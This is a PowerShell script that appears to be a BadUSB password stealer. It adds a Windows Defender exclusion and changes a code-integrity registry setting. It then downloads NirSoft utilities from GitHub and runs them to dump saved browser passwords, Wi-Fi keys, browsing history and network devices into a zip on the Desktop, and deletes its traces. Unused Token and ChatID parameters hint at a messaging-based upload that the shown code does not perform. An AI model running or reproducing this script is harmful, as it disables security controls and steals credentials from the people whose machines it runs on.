#                      _                        
#  _   _  ___  _   _  | | ___ __   _____      __
# | | | |/ _ \| | | | | |/ /  _ \ / _ \ \ /\ / /
# | |_| | (_) | |_| |_|   <| | | | (_) \ V  V / 
#  \__, |\___/ \__,_(_)_|\_\_| |_|\___/ \_/\_/  
#  |___/                                        

[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [ValidateScript({ -not [string]::IsNullOrWhiteSpace($_) })]
    [string]$Token,

    [Parameter(Mandatory = $true)]
    [ValidateScript({ -not [string]::IsNullOrWhiteSpace($_) })]
    [string]$ChatID
)

$basePath = "C:\Users\Public\Documents\scripts"
$dumpFolder = "$basePath\$env:USERNAME-$(get-date -f yyyy-MM-dd)"
$dumpFile = "$dumpFolder.zip"

# Create directory
New-Item -ItemType Directory -Path $basePath -Force | Out-Null
Set-Location $basePath
New-Item -ItemType Directory -Path $dumpFolder -Force | Out-Null
Add-MpPreference -ExclusionPath $basePath -Force
Set-ItemProperty `
  -Path "HKLM:\SYSTEM\CurrentControlSet\Control\CI\Policy" `
  -Name "VerifiedAndReputablePolicyState" `
  -Type DWord `
  -Value 0
CiTool --refresh --json

# Download necessary tools
Invoke-WebRequest https://github.com/tuconnaisyouknow/BadUSB_passStealer/blob/main/other_files/WirelessKeyView.exe?raw=true -OutFile WirelessKeyView.exe
Invoke-WebRequest https://github.com/tuconnaisyouknow/BadUSB_passStealer/blob/main/other_files/WebBrowserPassView.exe?raw=true -OutFile WebBrowserPassView.exe
Invoke-WebRequest https://github.com/tuconnaisyouknow/BadUSB_passStealer/blob/main/other_files/BrowsingHistoryView.exe?raw=true -OutFile BrowsingHistoryView.exe
Invoke-WebRequest https://github.com/tuconnaisyouknow/BadUSB_passStealer/blob/main/other_files/WNetWatcher.exe?raw=true -OutFile WNetWatcher.exe


# Execute tools to gather data
.\WNetWatcher.exe /stext connected_devices.txt
.\BrowsingHistoryView.exe /VisitTimeFilterType 3 7 /stext history.txt
.\WebBrowserPassView.exe /stext passwords.txt
.\WirelessKeyView.exe /stext wifi.txt

# Wait for the files to be fully written
while (!(Test-Path "passwords.txt") -or !(Test-Path "wifi.txt") -or !(Test-Path "connected_devices.txt") -or !(Test-Path "history.txt")) {
    Start-Sleep -Seconds 1
}

Move-Item passwords.txt, wifi.txt, connected_devices.txt, history.txt -Destination "$dumpFolder"

# Compress extracted data
Compress-Archive -Path "$dumpFolder\*" -DestinationPath "$dumpFile" -Force

# Wait until the ZIP file is created
while (!(Test-Path "$dumpFile")) {
    Start-Sleep -Seconds 1
}

# --- Сохранение архива на рабочем столе ---
$desktopPath = [Environment]::GetFolderPath("Desktop")
$destPath    = Join-Path $desktopPath ([System.IO.Path]::GetFileName($dumpFile))

# Проверяем, что архив существует, и копируем
if (!(Test-Path $dumpFile)) {
    exit 1
}

Copy-Item -Path $dumpFile -Destination $destPath -Force

# (опционально) убедиться, что файл появился на рабочем столе
while (!(Test-Path $destPath)) {
    Start-Sleep -Seconds 1
}

# --- Очистка временных файлов ---
Remove-Item -Path $dumpFolder -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item -Path $dumpFile   -Force -ErrorAction SilentlyContinue

exit